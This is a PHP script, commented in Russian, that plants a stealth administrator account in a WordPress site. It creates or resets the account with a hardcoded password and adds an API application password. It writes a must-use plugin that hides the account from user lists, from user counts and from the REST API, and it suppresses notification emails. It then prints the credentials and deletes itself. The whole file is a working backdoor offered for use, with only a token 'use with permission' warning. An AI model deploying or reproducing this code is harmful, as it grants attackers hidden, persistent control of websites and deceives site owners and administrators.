<?php
/**
 * WordPress Stealth Admin Creator + Full Hiding
 * Скрывает пользователя от ВСЕХ + создаёт Application Password
 * ВНИМАНИЕ: Используйте только на сайтах, где у вас есть разрешение!
 */

if ( !file_exists( 'wp-load.php' ) ) {
    die( 'wp-load.php not found. Place this script in WordPress root.' );
}
require_once 'wp-load.php';
require_once ABSPATH . WPINC . '/class-wp-application-passwords.php';

// ========== НАСТРОЙКИ ==========
$new_username = 'sys_support';
$new_password = '7k9mN2!xQ5vR8$pL3wA';
$new_email    = 'system@' . $_SERVER['HTTP_HOST'];
$app_name     = 'API_Integration_v2';
// ===============================

// Получаем базовый URL сайта
$site_url = ( is_ssl() ? 'https://' : 'http://' ) . $_SERVER['HTTP_HOST'];

// --- 1. Создание/обновление пользователя ---
$user_id = username_exists( $new_username );
if ( $user_id ) {
    wp_set_password( $new_password, $user_id );
    wp_update_user( array( 'ID' => $user_id, 'user_email' => $new_email ) );
} else {
    if ( email_exists( $new_email ) ) {
        $new_email = 'hidden_' . time() . '@' . $_SERVER['HTTP_HOST'];
    }
    $user_id = wp_create_user( $new_username, $new_password, $new_email );
    if ( is_wp_error( $user_id ) ) {
        die( json_encode([ 'error' => 'User creation failed: ' . $user_id->get_error_message() ]) );
    }
}

$user = new WP_User( $user_id );
if ( ! in_array( 'administrator', (array) $user->roles ) ) {
    $user->set_role( 'administrator' );
}

// --- 2. Создание Application Password ---
$app_password_plain = '';

if ( class_exists( 'WP_Application_Passwords' ) ) {
    $existing = WP_Application_Passwords::get_user_application_passwords( $user_id );
    $exists = false;
    foreach ( $existing as $item ) {
        if ( $item['name'] === $app_name ) {
            $exists = true;
            break;
        }
    }
    if ( ! $exists ) {
        $result = WP_Application_Passwords::create_new_application_password( $user_id, array( 'name' => $app_name ) );
        if ( ! is_wp_error( $result ) ) {
            list( $raw_password, $item ) = $result;
            // Форматируем для отображения
            $clean = preg_replace('/[^a-zA-Z0-9]/', '', $raw_password);
            $len = strlen($clean);
            if ( $len === 16 ) {
                $app_password_plain = implode(' ', str_split($clean, 4));
            } elseif ( $len === 24 ) {
                $app_password_plain = implode(' ', str_split($clean, 6));
            } else {
                $app_password_plain = $raw_password;
            }
        }
    }
}

// Если не удалось создать Application Password, используем обычный пароль
if ( empty( $app_password_plain ) ) {
    $app_password_plain = $new_password;
}

// --- 3. Скрытие пользователя (через mu-plugin) ---
$mu_plugin_dir = WPMU_PLUGIN_DIR;
$mu_plugin_file = $mu_plugin_dir . '/stealth-user-' . $user_id . '.php';

if ( !file_exists( $mu_plugin_dir ) ) {
    wp_mkdir_p( $mu_plugin_dir );
}

$mu_plugin_code = '<?php
/**
 * Stealth User Hiding - hides user ID: ' . $user_id . '
 */
add_action( "pre_get_users", function( $query ) {
    $hidden_id = ' . $user_id . ';
    $exclude = (array) $query->get( "exclude" );
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $query->set( "exclude", $exclude );
    }
}, 999 );

add_filter( "count_users", function( $result ) {
    $hidden_id = ' . $user_id . ';
    $result["total_users"]--;
    if ( isset( $result["avail_roles"]["administrator"] ) ) {
        $result["avail_roles"]["administrator"]--;
    }
    return $result;
}, 999 );

add_filter( "users_list_table_query_args", function( $args ) {
    $hidden_id = ' . $user_id . ';
    $exclude = isset( $args["exclude"] ) ? (array) $args["exclude"] : [];
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $args["exclude"] = $exclude;
    }
    return $args;
}, 999 );

add_filter( "rest_user_query", function( $prepared_args, $request ) {
    $hidden_id = ' . $user_id . ';
    $exclude = isset( $prepared_args["exclude"] ) ? (array) $prepared_args["exclude"] : [];
    if ( !in_array( $hidden_id, $exclude ) ) {
        $exclude[] = $hidden_id;
        $prepared_args["exclude"] = $exclude;
    }
    return $prepared_args;
}, 999, 2 );
';

if ( is_writable( $mu_plugin_dir ) || wp_is_writable( $mu_plugin_dir ) ) {
    file_put_contents( $mu_plugin_file, $mu_plugin_code );
}

// --- 4. Отключаем email-уведомления ---
update_user_meta( $user_id, '_is_stealth_admin', time() );
update_user_meta( $user_id, '_stealth_created_ip', $_SERVER['REMOTE_ADDR'] ?? 'unknown' );
add_filter( 'wp_new_user_notification_email', '__return_false', 10, 3 );
add_filter( 'wp_new_user_notification_email_admin', '__return_false', 10, 3 );

// --- 5. Вывод результата в браузер ---
$result = [
    'url' => $site_url,
    'username' => $new_username,
    'password' => $app_password_plain
];

// Очищаем буферы и выводим JSON
ob_clean();
header('Content-Type: application/json; charset=utf-8');
echo json_encode($result, JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);

// --- 6. Самоудаление скрипта ---
$script_path = __FILE__;
if ( file_exists( $script_path ) && is_writable( $script_path ) ) {
    ob_end_flush();
    flush();
    unlink( $script_path );
}
?>
